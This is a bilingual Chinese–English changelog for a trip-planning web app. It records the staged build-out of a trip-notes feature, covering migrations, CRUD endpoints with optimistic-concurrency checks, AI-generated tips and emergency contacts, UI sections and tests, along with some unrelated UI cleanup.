- `tests/unit/trip-notes-page.test.tsx` 2 條新測試：
  - `PR22 — pretrip section render 2 AI buttons (一般 + 住宿)`：驗 2 button testid + label「一般」/「住宿」+ aria-label distinct
  - `PR22 — emergency section still has 1 AI button (no lodging counterpart)`：驗 emergency 只有 1 AI button，無 lodging counterpart

Total trip-notes-page unit test: 13 → 15

## [2.34.22] - 2026-05-29

**Feature — 行程筆記 PR22：lodging-tips AI UI trigger（補完 3/3 AI prompts UX）**

PR12 frontend AI button 只 wire 2/3 prefix（pretrip→tips, emergency→emergency）。lodging-tips backend 已 work end-to-end（驗證 ship 7 hotel-specific Claude rows）但缺 UI trigger。

PR22 完整補 UX：行前須知 section header 拆成 2 個 AI button：
- 「✦ 一般」→ tips prompt（貨幣 / 通訊 / 簽證 / 禮儀 等普通行前須知）
- 「✦ 住宿」→ lodging-tips prompt（基於行程飯店生成 hotel-specific 建議）

緊急聯絡 section 保持單一「✦ AI」button。對齊 design doc Premise 6（AI button 只在行前須知 + 緊急聯絡 section header）。

### Changed

- `src/pages/TripNotesPage.tsx`：行前須知 section render 2 個 AI button + 緊急聯絡保 1 個
- 新 testid: `trip-notes-ai-btn-pretrip-lodging`
- 兩 pretrip button 都 disabled when aiJob !== null（互鎖防多重觸發）

## [2.34.21] - 2026-05-29

**Polish — HuiYun import script aggregated row title cleanup**

QA loop visual inspection 發現 HuiYun import 產生的 aggregated row title「行前提醒（from emergency notes）」對 user 暴露 script 內部細節（"from emergency notes" 是 debugging annotation）。改為「保險 / 住宿地址」（描述實際內容）。

### Changed

- `scripts/import-huiyun-trip-notes.ts:140` — title「行前提醒（from emergency notes）」→「保險 / 住宿地址」
- HuiYun prod row 同步 UPDATE 改新 title

## [2.34.20] - 2026-05-28

**Fix — 行程筆記 token hardcode cleanup (pr2-tokens regression)**

QA loop sweep 發現 4 個 trip-notes section components 各自有 11px hardcode (Emergency / Reservations / Lodgings / Pretrip section-chip) + Pretrip 還有 10px hardcode。pr2-tokens.test.ts 2 條 fail。改成 token：

### Fixed

- `src/components/trip-notes/{Emergency,Reservations,Lodgings,Pretrip}Section.tsx`：
  - 4 個 ai-chip / kind-chip / section-chip 的 `font-size: 11px` → `var(--font-size-caption2)`
- `src/components/trip-notes/PretripSection.tsx`：
  - section-chip uppercase 的 `font-size: 10px` → `var(--font-size-eyebrow)`

`pr2-tokens.test.ts` 16/16 pass after fix.

## [2.34.19] - 2026-05-28

**Test — 行程筆記 PR19 / 19：TripCardMenu「行程筆記」menu item regression test (B-3 / Phase 完整)**

`tests/unit/trip-card-menu-notes-entry.test.tsx` — 4 條 PR14 regression test。完整 19 PR phase B-1/B-2/B-3 ship 完成。

### Added

- `tests/unit/trip-card-menu-notes-entry.test.tsx` 4 條：
  - 行程筆記 menu item 渲染 when onNotes provided
  - 行程筆記 menu item 不渲染 when onNotes omitted（向後相容）
  - click → onNotes(tripId) called
  - menu items 順序對：編輯 / 共編 / AI 健檢 / **行程筆記** / 刪除

### B-1 / B-2 / B-3 phase 完整 — 行程筆記 feature shipped

19 PR / 12 day session：

| Phase | PRs (versions) | Status |
|---|---|---|
| B-1 (CRUD) | v2.34.0 - 2.34.8 + 2.34.4 polish | ✓ migration + backend + 5 sections UI |
| B-2 (AI) | v2.34.9 - 2.34.12 | ✓ generate endpoint + completion hook + frontend trigger + verified end-to-end (6 emergency contacts inserted by Claude) |
| B-3 (polish + test) | v2.34.13 - 2.34.19 | ✓ day_id picker / menu entries / unit tests (38) / E2E spec / DESIGN.md update |

**Test coverage**：
- Migration: 17 tests
- Import: 9 tests
- Backend GET: 13 tests
- Backend mutations: 22 tests
- Generate endpoint: 8 tests
- Completion hook: 7 tests
- Page shell: 13 tests
- FlightsSection: 9 tests
- 4 sections batch: 16 tests
- TripCardMenu regression: 4 tests
- E2E: 4 specs
- **Total: 122 tests covering trip-notes feature**

## [2.34.18] - 2026-05-28

**Docs — 行程筆記 PR18 / 19：DESIGN.md add Trip Notes section**

DESIGN.md 加 `### Trip Notes Page (\`tp-notes-*\`)` 章節，作為 source of truth for future polish + component reuse。

### Added

- `DESIGN.md` 加 Trip Notes Page section 對齊 AI Health Check Page pattern，包含：
  - Route + 入口（TripCardMenu / EmbeddedActionMenu）
  - Accordion responsive 行為 (mobile / desktop ≥768px)
  - 4 state (loading / error / empty / hasData / ai-pending)
  - AI button location + disabled state + 30s debounce
  - Visual specs (section card / icon box 36×36 / Edit mode 2px accent box-shadow / ConfirmModal delete)
  - autosave 對齊 v2.33.108 OCC pattern
  - Stop Type Color exception（emergency kind icon semantic 色 — police/medical destructive、embassy accent、hotel success）

## [2.34.17] - 2026-05-28

**Test — 行程筆記 PR17 / 19：E2E happy path spec**

`tests/e2e/trip-notes.spec.js` — Playwright E2E test cover trip-notes page read path。

### Added

- `tests/e2e/trip-notes.spec.js` 4 條：
  - render TitleBar + 5 section accordion 全 visible
  - section meta counts 對 (1 個航段 / 1 間 / 1 筆 / 2 項 / 2 個聯絡人)
  - AI button 只在 pretrip + emergency 兩 section
  - empty trip → empty hero「建立行程筆記」

`page.route` mock `/api/trips/:id/notes$` 帶 fixture 包含每 section 至少 1 row + 1 AI-generated row 驗證 chip 顯示。

## [2.34.16] - 2026-05-28

**Test — 行程筆記 PR16 / 19：Lodgings / Reservations / Pretrip / Emergency batch unit tests**

16 條 unit test 覆蓋其他 4 個 section component。批 1 PR ship coverage。

### Added

- `tests/unit/notes-sections-coverage.test.tsx` 16 條：
  - **LodgingsSection** 4 條：empty / display chip / Add POST / ConfirmModal「刪除住宿」
  - **ReservationsSection** 3 條：display kind chip / 5-kind enum labels / Edit PATCH OCC
  - **PretripSection** 4 條：display section chip / AI chip 視覺 / manual no AI chip / Add POST
  - **EmergencySection** 5 條：display kind icon + phone / tel: href / AI chip / Add POST / ConfirmModal「刪除聯絡人」

## [2.34.15] - 2026-05-28

**Test — 行程筆記 PR15 / 19：FlightsSection unit test coverage**

9 條 unit test 覆蓋 FlightsSection 全 CRUD flow。Add / Edit / Delete / no-change blur / ConfirmModal / boarding pass display。

### Added

- `tests/unit/flights-section.test.tsx` 9 條：
  - empty (0 row) → 只 add button
  - boarding pass display (airline / flight_no / time / airport)
  - Add → POST + onChange callback + edit mode
  - Edit airline blur → PATCH with field + expectedVersion OCC
  - no-change blur → no PATCH (optimize)
  - close edit button → exit edit mode
  - Trash icon → ConfirmModal「刪除航班？CI 120」
  - Confirm 刪除 → DELETE call + onChange empty

## [2.34.14] - 2026-05-28

**Polish — 行程筆記 PR14 / 19：TripCardMenu + EmbeddedActionMenu 加「行程筆記」入口**

行程列表 trip card kebab menu + 行程詳細頁 ⋯ menu 都加「行程筆記」入口。對齊 AI 健檢同 menu pattern。

### Added

- `src/components/trip/TripCardMenu.tsx` — 加 `onNotes` optional prop + 「行程筆記」 menu item (file-text icon)。順序：編輯 / 共編 / AI 健檢 / **行程筆記** / 刪除
- `src/pages/TripsListPage.tsx`：
  - TripsListPage card menu wire `onNotes={(id) => navigate('/trip/:id/notes')}`
  - `EmbeddedActionMenu` (詳細頁⋯) 也加同 prop + 同 menu item
- 用 file-text icon 對齊 NotesPage empty hero bubble icon

## [2.34.13] - 2026-05-28

**Polish — 行程筆記 PR13 / 19：Lodgings day_id picker + day chip reverse navigation (B-3 開始)**

PR6 defer 的 day_id Day picker UI + design doc Premise 5.2 反向 navigation。住宿 row 顯 day chip click → navigate `/trips?selected=:id&day=N`。

### Added

- `src/components/trip-notes/LodgingsSection.tsx`：
  - Edit mode 加 `<select>` connect 到 Day（從 `TripContext` 取 trip.days）
  - 「不連結特定 Day」option + per-day option `Day N [· title]`
  - Display mode 顯 `.is-day` chip（accent-subtle bg + 「Day N → 」）
  - Day chip click → `navigate(routes.tripsSelected(tripId)&day=N)` 反向跳到 TripPage 對應 day
  - `useContext(TripContext)` 取 days array

## [2.34.12] - 2026-05-28

**Feature — 行程筆記 PR12 / 19：frontend AI button trigger + pending banner + polling (B-2 完整)**

完整 AI generation user flow 上線！AI button click → POST /generate → polling 直到 completed → refetch + success toast。B-2 phase 完整。

### Added

- `src/pages/TripNotesPage.tsx`：
  - `useRequestSSE(aiJob?.requestId)` polling — 跟 chat / 健檢同 pattern (SSE + 30s safety net poll)
  - `handleAiTrigger(docType)` — POST /api/trips/:id/notes/:type/generate + 鎖 aiJob 狀態
  - 行前須知 AI button → `docType = 'tips'`（general-tips prompt）
  - 緊急聯絡 AI button → `docType = 'emergency'`
  - **Pending banner**：accent-subtle bg + pulse dot animation + 「AI 正在生成 ... 通常 3-7 分鐘完成」
  - AI button disabled + text 改「生成中…」when active
  - Terminal status (completed/failed) → clear aiJob + 完成 / 失敗 handler
  - 完成 → loadData() refetch aggregator + showToast 「AI 生成完成（緊急聯絡）」success 4s
  - 失敗 → setAiError → AlertPanel.is-error 持續可見 + 「關閉」action
- pulse animation CSS keyframes (`prefers-reduced-motion` 停)

### B-2 phase 完整 (PR9-12)

| PR | Backend | Frontend |
|---|---|---|
| PR9 | POST /generate endpoint + debounce + trigger | — |
| PR10 | Completion hook + parseNotesItems + dedup + INSERT routing | — |
| PR12 | — | AI button + polling + pending banner + completed toast |

PR11 (mac mini tp-* skill update) 不需要 — prompt 自含 instruction，tp-request 通用處理 chat-style request。

## [2.34.10] - 2026-05-28

**Feature — 行程筆記 PR10 / 19：applyNotesGenerationCompletion hook 接 PATCH /api/requests/:id**

AI generation 完成後自動 parse Claude reply → INSERT 對應 section row。對齊 v2.33.102 CR-8 linkage table pattern（confused-deputy 防護）。

### Added

- `functions/api/requests/[id]/index.ts` 加 PR10 hook：
  - SELECT `trip_note_ai_jobs` linkage row → 識別 notes generation request (對齊 CR-8 fix)
  - `applyNotesGenerationCompletion(db, tripId, requestId, jobId, docType, request)` — 路由 docType → 對應 INSERT logic
  - `lodging-tips` + `tips` → INSERT `trip_pretrip_notes` with ai_source 區分 (對齊 ai_source partial index)
  - `emergency` → INSERT `trip_emergency_contacts` with kind 7-enum narrowed (unknown kind → 'other')
  - `parseNotesItems` 獨立 parser（health-check `parseFindings` 要求 `severity` 會把 notes items 全 filter 掉）
  - Dedup: LOWER(TRIM(title)) / LOWER(TRIM(name)) exact match skip 既有 row
  - UPDATE `trip_note_ai_jobs` status=completed/failed + inserted_count + error_message + completed_at
  - Rewrite `trip_requests.reply` 為 user-friendly summary「AI 生成完成 — 已新增 N 個項目」+ [前往行程筆記] link
- `tests/api/trip-notes-completion-hook.integration.test.ts` 7 條：lodging-tips INSERT + ai_source / tips ai_source=general-tips 區分 / emergency kind narrow / dedup skip 既有 / failed status 寫 error_message / 無 linkage no side effect / reply 改 summary

## [2.34.9] - 2026-05-28

**Feature — 行程筆記 PR9 / 19：POST /generate AI 觸發 endpoint (B-2 phase 開始)**

行程筆記 AI generation B-2 phase 開始。POST /api/trips/:id/notes/:type/generate 觸發 AI 生成行前須知 / 緊急聯絡內容。

### Added

- `functions/api/trips/[id]/notes/[type]/generate.ts`：
  - type 限 'lodging-tips' / 'tips' / 'emergency' (對齊 design doc Premise 6 + trip_note_ai_jobs.doc_type CHECK enum)
  - INSERT `trip_requests` with `[行程筆記-{type}]` prefix AI prompt (繁中)
  - INSERT `trip_note_ai_jobs` linkage row (對齊 v2.33.102 CR-8 confused-deputy fix)
  - Fire-and-forget trigger Mac Mini api-server (8s AbortController 對齊 v2.33.113)
  - 30s debounce — 同 trip+type pending → return existing job (防 user 多次 click 浪費 quota)
  - Return 202 + { jobId, requestId, status: 'pending', tripId, docType }
- `tests/api/trip-notes-generate.integration.test.ts` 8 條：3 valid types / invalid type 400 / PERM_DENIED / trip_requests prefix / linkage row 對 / debounce 重複返回 existing job

### Pending

- PR10: applyNotesGenerationCompletion hook integration into PATCH /api/requests/:id (識別 trip_note_ai_jobs linkage + parse reply → INSERT 對應 section table rows)
- PR11: mac mini tp-* skill spawn handler (sub-section selection logic)
- PR12: frontend AI button click → POST generate + polling
- PR13: pending banner + completed toast + AlertPanel failed

## [2.34.8] - 2026-05-28

**Feature — 行程筆記 PR8 / 19：行前須知 + 緊急聯絡 CRUD UI（B-1 phase 完整）**

第 4、5 個 section CRUD UI 一波 ship 完整 B-1 phase。AI 建議 chip 顯示但 AI generation flow PR9+ 才接。

### Added

- `src/components/trip-notes/PretripSection.tsx` — 行前須知 3 fields edit（分類 / 標題 / 內容 markdown textarea）+ AI 建議 chip + 分類 chip
- `src/components/trip-notes/EmergencySection.tsx` — 緊急聯絡 5 fields edit + kind enum (personal/embassy/police/medical/insurance/hotel/other) + kind icon (color-coded: 報警/醫療 destructive red / embassy accent / hotel success green) + 「tel:」phone 撥號 button (44px tap target)
- TripNotesPage `kind` field narrow 成 7-value union 對齊 type

### Status — B-1 phase 完整 5/5

| Section | CRUD UI | AI |
|---|---|---|
| 航班 (PR5) | ✓ | — (純手動) |
| 住宿 (PR6) | ✓ | — (純手動) |
| 預訂 (PR7) | ✓ | — (純手動) |
| 行前須知 (PR8) | ✓ | PR9+ AI generation 接 |
| 緊急聯絡 (PR8) | ✓ | PR9+ AI generation 接 |

## [2.34.7] - 2026-05-28

**Feature — 行程筆記 PR7 / 19：預訂 ReservationsSection CRUD UI + kind enum**

第三個 section CRUD UI。kind enum dropdown（餐廳/體驗/門票/交通/其他）+ 7 fields edit + autosave OCC + drag-reorder + ConfirmModal delete。

### Added

- `src/components/trip-notes/ReservationsSection.tsx`：
  - Display：kind chip (accent-subtle) + title + 預訂時間 + 人數 + 編號 + 電話 + 備註
  - Edit：8 fields incl. kind select dropdown + datetime + textarea note
  - kind enum 5 種 onBlur + onChange 都觸發 save (select 行為跨瀏覽器一致)
- `src/pages/TripNotesPage.tsx` — TripReservation `kind` 從 string narrow 成 5-value union 對齊 type
- wire `<ReservationsSection>` 進預訂 section body

## [2.34.6] - 2026-05-28

**Feature — 行程筆記 PR6 / 19：住宿 LodgingsSection CRUD UI**

第二個 section CRUD UI。沿用 FlightsSection pattern，住宿 row layout（名稱大字 + chip 訂房編號 + 入住/退房 + 地址 + 備註）+ 7 fields edit + autosave OCC + drag-reorder + ConfirmModal delete。HuiYun 3 個 imported 住宿可在前端顯示 / 編輯。

### Added

- `src/components/trip-notes/LodgingsSection.tsx`：
  - Display：飯店名稱（15px bold）+ 訂房編號 chip + 入住→退房 range + 地址 + 備註
  - Edit mode：7 fields 2-col grid（name / address 全寬 + check_in/out datetime + booking_no / phone + note 全寬 textarea）
  - PATCH 對齊 v2.33.108 OCC `expectedVersion` STALE_ENTRY → AlertPanel
  - Drag-reorder + optimistic + revert
  - ConfirmModal delete
- `src/pages/TripNotesPage.tsx` — wire `<LodgingsSection>` 進住宿 section body

### Deferred

- `day_id` Day picker UI 還沒接（PR6 簡化先沒做）— 後續 polish PR 補 Day select dropdown + 反向 navigation TripPage hotel POI → notes focus

## [2.34.5] - 2026-05-28

**Feature — 行程筆記 PR5 / 19：航班 section CRUD UI + 7 fields inline edit + drag-reorder**

第一個 section CRUD UI 上線。航班 boarding pass row + 7 fields inline edit + click-to-edit + @dnd-kit drag-reorder + ConfirmModal delete。autosave 對齊 v2.33.108 OCC pattern。

### Added

- `src/components/trip-notes/FlightsSection.tsx`：
  - Display mode — boarding pass layout（航空 + 航班 chip top row + 從→到 grid with 22px 起飛/抵達 time + airport + date）
  - Edit mode — 7 inputs 2-col grid（airline / flight_no / depart_airport / arrive_airport / depart_at datetime / arrive_at datetime / note textarea）
  - **autosave on blur**（對齊 v2.33.108 + 設計 doc Premise）— PATCH `/api/trips/:id/notes/flights/:id` with `expectedVersion` OCC
  - **Drag-reorder** via `@dnd-kit/sortable` → PATCH `/flights/reorder` bulk + optimistic update + revert on error
  - **Delete** via `<ConfirmModal>` (對齊 DESIGN.md「Destructive 必走 ConfirmModal」)
  - **Add** auto-create empty row + auto-enter edit mode → user 即時填寫
  - **Error** → `<AlertPanel variant="error">` 持續可見 (DESIGN.md L549) + 重試按鈕
- `src/pages/TripNotesPage.tsx`：
  - import + wire `<FlightsSection>` 進航班 section body
  - 加 `.tp-notes-section-body.is-placeholder` modifier 分開 CRUD 區與 placeholder 文字
  - flights array mutation 透過 `onChange(next)` 上拋給 TripNotesPage state — single source of truth

### Notes

- FlightsSection 用 boarding pass row + datetime input (browser native picker)
- `disabled={isEditing}` 在 useSortable 上 — edit mode 不能拖
- mockup-aligned visual：22px 大時間 tabular-nums + `✈` icon + 1px hairline divider with arrow tail
- `prefers-reduced-motion` 沿用既有 fade transition

## [2.34.4] - 2026-05-28

**Polish — 行程筆記 PR4 QA follow-up：TitleBar + empty hero eyebrow 顯 trip name**

Browser QA 後發現 mockup spec 規定 hero eyebrow + titlebar subtitle 應顯 trip 名稱，但 PR4 hardcoded「此行程」。改 useContext(TripContext) 取 trip name。TripLayout 已經 wrap 整個 `/trip/:tripId/*` 路徑，所以 context 預設可用。Fallback 為「此行程」保 test 環境不在 Router 內 mount 仍能 render。

### Changed

- `src/pages/TripNotesPage.tsx`：
  - 加 `useContext(TripContext)` 取 trip name (`tripCtx?.trip?.title`)
  - TitleBar `title` 從 `'行程筆記'` 改成 `${trip name ? '行程筆記 — ${trip name}' : '行程筆記'}`
  - Empty hero eyebrow 從 hardcoded `'此行程'` 改成 `tripName ?? '此行程'`

對齊 mockup `v1-accordion-stack.html` desktop 顯「行程筆記 — 沖繩 7 日」+ `v1-states.html` empty hero eyebrow 顯 trip name。

## [2.34.3] - 2026-05-28

**Feature — 行程筆記 PR4 / 19：NotesPage React shell + accordion frame + skeleton + empty hero**

`/trip/:tripId/notes` 全頁上線。13 條 unit test 全綠。Mockup v1-accordion-stack + v1-states sign-off 對齊。

### Added

- `src/pages/TripNotesPage.tsx` — page shell with 4 state:
  - **loading**: 3 row shimmer skeleton (`prefers-reduced-motion` 停 animation)
  - **error**: `<AlertPanel variant="error" actionLabel="重試">` 持續可見 + 對齊 DESIGN.md L549 (儲存失敗 surface) 文案三件事 (發生什麼事 / 怎麼做 / 資料是否保留)
  - **empty (counts=0)**: hero「建立行程筆記」+ 5 dot progress + 5 section collapsed accent border (`.tp-notes-section.is-suggested` 在航班 + `is-warn` meta「建議先填」引導第一步)
  - **hasData**: 5 section accordion + meta count（「N 個航段」/「N 間」/「N 筆」/「N 項」/「N 個聯絡人」）
- `src/entries/main.tsx` — `<Route path="notes" element={<TripNotesPage />}>` 註冊在 `/trip/:tripId/*` 下
- `src/components/shared/Icon.tsx` — 加 `check-square` (預訂 section) + `file-text` (empty hero bubble)
- `tests/unit/trip-notes-page.test.tsx` — 13 條：render testid / loading skeleton / error AlertPanel + 重試 / empty hero + 5 dot / 5 sections + meta / 航班 is-suggested + 建議先填 / AI button 只在 pretrip + emergency / mobile default 只 航班 is-open / chevron toggle + aria-expanded / count meta / aria-controls / TitleBar / apiFetch 路徑對

### Responsive

- Mobile (compact): default 只 航班 is-open，其他 4 摺疊（節省 scroll）
- Desktop ≥768px: 5 個 section 全 is-open（一覽全資料），透過 `matchMedia('(min-width: 768px)')` listener resize 動態切換

### Accordion semantics

- `<button>` head + `aria-expanded` + `aria-controls` 給 screen reader
- AI button stopPropagation 不觸發 section toggle
- chevron 旋轉 180° via CSS transform 200ms cubic-bezier(0.2, 0.8, 0.2, 1)

### CRUD UI placeholder

5 section body 內顯「尚未填寫，加項即可。」或「已有 N 項，待後續 PR 接 CRUD UI。」。PR5-8 各 section CRUD UI inline edit + autosave + drag-reorder 接進來。

### Notes

- 對齊 `feedback_mockup_variants_span_form_factors` — V1 Accordion 是 sign-off 選定的 form factor
- 對齊 `feedback_polish_in_same_pr` — pre-existing test fail 都不在本 PR；本 PR 引入的 hardcoded 11px 一併 fix (`var(--font-size-caption2)`)
- AI generation flow (PR9+) 還沒接，AI button click 暫 noop

## [2.34.2] - 2026-05-28

**Feature — 行程筆記 PR3 / 19：mutation endpoints + OCC 409 + 22 條 integration test**

POST / PATCH / DELETE / reorder 5 個 section 都齊全。共用 `_shared.ts` 抽出 4 個 helper（createNotesRow / updateNotesRow / deleteNotesRow / reorderNotesRows）+ ALLOWED_FIELDS whitelist + enum validation。對齊 v2.33.108 OCC `expectedVersion` 409 STALE_ENTRY pattern。

### Added

- `functions/api/trips/[id]/notes/_shared.ts` extended：
  - `ALLOWED_FIELDS` map per-table whitelist（snake_case，`version` 不在 — autosave OCC bump 由 SQL CAS）
  - `createNotesRow(ctx, table)` — POST handler，auto sort_order = MAX+1，body 不能 inject `trip_id`（path 提供），201 + row
  - `updateNotesRow(ctx, table)` — PATCH handler，OCC `expectedVersion` CAS，cross-trip rowId 403，empty body 400
  - `deleteNotesRow(ctx, table)` — DELETE handler，cross-trip rowId 403
  - `reorderNotesRows(ctx, table)` — bulk PATCH，body `{ items: [{ id, sortOrder }] }`，D1 batch atomic，cross-trip id 403
  - `validateEnums` helper — `kind` (reservations/emergency) + `ai_source` (pretrip) 400 早返回避免 500
- `functions/api/trips/[id]/notes/{flights,lodgings,reservations,pretrip,emergency}.ts` 5 個 file 加 `onRequestPost`
- `functions/api/trips/[id]/notes/{flights,lodgings,reservations,pretrip,emergency}/[rowId].ts` 5 個 file — `onRequestPatch` + `onRequestDelete`
- `functions/api/trips/[id]/notes/{flights,lodgings,reservations,pretrip,emergency}/reorder.ts` 5 個 file — `onRequestPatch`
- `tests/api/trip-notes-mutations.integration.test.ts` 22 條：
  - POST：auto sort_order / 用 user 指定 / kind enum 5 種接受 / 1 種拒絕 / ai_source null / cross-trip trip_id inject 被 ignore / 非授權 403
  - PATCH：note update / expectedVersion match bump 1→2 / mismatch 409 STALE_ENTRY / cross-trip 403 / 不存在 404 / empty body 400
  - DELETE：row gone / cross-trip 403
  - reorder：3 row sort_order swap + version bump on all / cross-trip id 403 / empty items 400 / 非 number id 400

## [2.34.1] - 2026-05-28

**Feature — 行程筆記 PR2 / 19：backend GET endpoints + import script JSON parser hotfix**

5 個 per-section GET + 1 aggregator + import script wrangler banner strip。13 條 integration test。

### Added

- `functions/api/trips/[id]/notes.ts` — aggregator `GET /api/trips/:id/notes` 一次回 5 section（flights / lodgings / reservations / pretripNotes / emergencyContacts）。5 個 parallel SELECT，camelCase response (deepCamel auto)，PERM_DENIED 對非授權 user
- `functions/api/trips/[id]/notes/_shared.ts` — `listNotesSection(ctx, table)` helper 抽出 auth check + SELECT * + ORDER BY pattern，5 個 per-section endpoint 共用
- `functions/api/trips/[id]/notes/flights.ts` — `GET /api/trips/:id/notes/flights`
- `functions/api/trips/[id]/notes/lodgings.ts` — `GET /api/trips/:id/notes/lodgings`
- `functions/api/trips/[id]/notes/reservations.ts` — `GET /api/trips/:id/notes/reservations`
- `functions/api/trips/[id]/notes/pretrip.ts` — `GET /api/trips/:id/notes/pretrip`
- `functions/api/trips/[id]/notes/emergency.ts` — `GET /api/trips/:id/notes/emergency`
- `tests/api/trip-notes-get.integration.test.ts` — 13 條：aggregator 5 section / empty trip / camelCase response 欄位對齊 / ORDER BY sort_order 對 / PERM_DENIED / per-section { items: [...] } shape / pretrip ai_source NULL vs general-tips vs lodging-tips 都 surface / emergency phone / kind 對

### Fixed

- `scripts/import-huiyun-trip-notes.ts` idempotent guard JSON parser bug — wrangler v4 `--json` output 前段有 banner (`🌀 ...` lines)，原 `JSON.parse(out)` 直接爆「Unexpected identifier "Cloudflare"」導致 `--apply` 跑不起來。改 `out.slice(out.indexOf('['))` strip banner 後再 parse

## [2.34.0] - 2026-05-28

**Feature epoch — 行程筆記 (Trip Notes) PR1 / 19：migration 0073 + 5 table + AI linkage + HuiYun rescue import**

行程筆記 feature 第一版：跨工具的 trip-level metadata（航班 / 住宿 / 預訂 / 行前須知 / 緊急聯絡）集中入 Tripline，不再切換 TripIt / Notion / Wanderlog。AI 可代寫 3 個 prompt prefix（lodging-tips / general-tips / emergency）。

完整 design doc: `~/.gstack/projects/raychiutw-trip-planner/ray-master-design-20260528-144009.md`（reviewer iter 2 / 9 of 10 PASS）
Mockup sign-off (V1 Accordion Stack): `docs/design-sessions/2026-05-28-trip-notes/v1-accordion-stack.html` + `v1-states.html`（含 audit 7 項全修：toast→AlertPanel / Copy Rules 3 件事 / class tp-notes-* / hero 純色 / phone btn token / AI ghost button family）

### Added

- `migrations/0073_trip_notes.sql` — 6 個新 table：
  - `trip_flights` 純手動，9 columns（航空公司 / 航班 / 艙等 / 出發抵達機場 / 出發抵達時間 / note）+ version OCC
  - `trip_lodgings` 純手動，9 columns（名稱 / 地址 / 入退房 / 訂房號 / 電話 / note）+ 可選 `day_id` ON DELETE SET NULL + version OCC
  - `trip_reservations` 純手動，9 columns（kind enum 限 restaurant/experience/ticket/transport/other / title / 時間 / 人數 / 預訂編號 / 電話 / note）+ version OCC
  - `trip_pretrip_notes` 可 AI（lodging-tips + general-tips 共用，靠 `ai_source` 區分避免 dedup 互相污染）— `section` / `title` / `content` markdown / `ai_generated` / `ai_source` / version OCC + partial index `idx_trip_pretrip_notes_ai_source WHERE ai_source IS NOT NULL`
  - `trip_emergency_contacts` 可 AI — kind enum 限 personal/embassy/police/medical/insurance/hotel/other + version OCC
  - `trip_note_ai_jobs` linkage table — UNIQUE `request_id` REFERENCES trip_requests + doc_type CHECK enum + status pending/completed/failed + inserted_count + error_message。對齊 v2.33.102 CR-8 trip_health_reports.request_id pattern（避免 v2.33.27 prefix sniffing）
- `migrations/rollback/0073_trip_notes_rollback.sql` — 反向 DROP 順序考慮 FK
- `scripts/import-huiyun-trip-notes.ts` — one-shot import HuiYun trip 舊 `backups/2026-03-28T18-21-54/trip_docs.json` 進新表。Mapping policy：7 checklist cards → 7 trip_pretrip_notes (markdown bullet list) + 4 emergency contacts → 4 trip_emergency_contacts (110→police / 119→medical / 駐外館→embassy) + 3 emergency notes 聚合成 1 額外 trip_pretrip_notes + 3 hotels (Mercure / BUZZ RESORT / HOPE VILLA) → 3 trip_lodgings (cross-ref checklist + emergency)。Idempotent guard 偵測既有 row → skip
- `tests/unit/migration-0073-trip-notes.test.ts` — 17 條：6 table 存在 + version OCC + ai_source partial index + 4 CHECK enum + UNIQUE constraint + CASCADE / SET NULL
- `tests/unit/import-huiyun-trip-notes.test.ts` — 9 條 buildImportPlan pure mapping：3 table 都有 / 7 cards → 8 pretrip rows / 4 contacts / 3 hotels / kind 對 / sort_order 遞增 / markdown bullet / ai_generated=0 ai_source=null
- `docs/design-sessions/2026-05-28-trip-notes/` — 4 mockup HTML + 4 PNG（V1 accordion + V2 tab + V3 cards + V1 states matrix）

### Changed

- `VERSION` 2.33.143 → 2.34.0（feature epoch bump，後續 trip-notes 19 PR 用 2.34.x）

## [2.33.143] - 2026-05-28

**Fix — 拔除剩餘 2 處 SaveStatus + 刪 component**

User feedback「都要拔」— 接續 v2.33.139 titleBar 拔 SaveStatus 後，最後 2 處 instance (TimelineRail inline note edit + TravelPillDialog footer) 也拔。0 caller 後整個 SaveStatus.tsx component file 刪除。

### Changed

- `src/components/trip/TimelineRail.tsx`：
  - 拔 `SaveStatus` import + `InlineError` import（後者 note error 一併走 toast 後 unused）
  - 拔 `.tp-rail-note-actions` 內 `<SaveStatus state={...} error={...} onRetry={...} />` JSX
  - 拔下方 `noteAutosave.state === 'error' && <InlineError>` 重複 surface
  - 新增 `lastNoteErrorRef` + `useEffect` 監聽 `noteAutosave.state==='error'` → `showToast('備註儲存失敗：...', 'error', 6000)`（state-transition 防 toast spam）
  - 完成 button + ⌘+↩ kbd hint 保留
- `src/components/trip/TravelPillDialog.tsx`：
  - 拔 `SaveStatus` import，加 `showToast` from `Toast`
  - 拔 `.tp-travel-dialog-footer` 內 `<SaveStatus>`，footer 只剩 `關閉` button
  - 新增 `lastErrorRef` + `useEffect` 監聽 `autosave.state==='error'` → `showToast('交通方式儲存失敗：...', 'error', 6000)`

### Removed

- `src/components/shared/SaveStatus.tsx` — 整 component file 刪除（0 caller）
- `tests/unit/edit-entry-empty-body-race-fix.test.ts` 內 PR12 (B) SaveStatus 4 條 assertion 刪除（component 不存在）+ 既有 setError 殘留 assertion 改寫對齊 v2.33.139 拔 error state 後現況

### Added

- `tests/unit/savestatus-component-removed.test.ts`：8 條 regression
  - TimelineRail：無 SaveStatus/InlineError import / note-actions block 無 SaveStatus / error toast useEffect / 完成 button 仍存在
  - TravelPillDialog：showToast import 加 / footer 無 SaveStatus / error toast useEffect / 關閉 button 仍存在
  - SaveStatus.tsx 檔案不存在驗證
  - 全 codebase grep — `src/` 0 個 `import SaveStatus` 殘留
- `tests/unit/travel-pill-tap-switch.test.tsx`：原「PATCH fail → SaveStatus 顯 error」assertion 改寫 → toastBus subscribe 攔截驗 `showToast('交通方式儲存失敗', 'error')` 觸發

### Verification

- vitest 30/30 pass (3 affected test files)
- tsc --noEmit clean

## [2.33.142] - 2026-05-28

**Fix — AccountPage display_name 改 inline 編輯 + blur auto-save（拔 modal）**

User feedback 2026-05-28：「筆的編輯 直接修改名稱 離開焦點後 auto save, 不要 pop 編輯窗」。v2.33.122 用 modal 對話框（overlay + dialog + 取消/儲存 button），user 想要直接 inline edit pattern。

### Changed

- `src/pages/AccountPage.tsx`：
  - 拔 `showEditNameModal` state，改 `editingName: boolean` + `draftName: string` + `nameInputRef: HTMLInputElement` + `draftBaselineRef`（無改 skip API call）
  - 拔 modal JSX block（overlay + dialog + 取消/儲存 button + 60+ 行）
  - Hero name JSX 改條件 render：`editingName ? <input/> : <h2/+button/>`
  - `<h2 className="tp-account-hero-name">` 加 `onClick={startEditName}` + `cursor:text`（name 本身可點）
  - `<input>` `onBlur={commitEditName}` + `Enter`→blur (trigger save) / `Escape`→cancel revert
  - 成功路徑 silent（無 toast）— 對齊 user 一脈相承「右上角不用顯示狀態」靜默 auto-save 原則
  - 失敗路徑保留 `showToast(msg, 'error')` 對齊 mockup spec
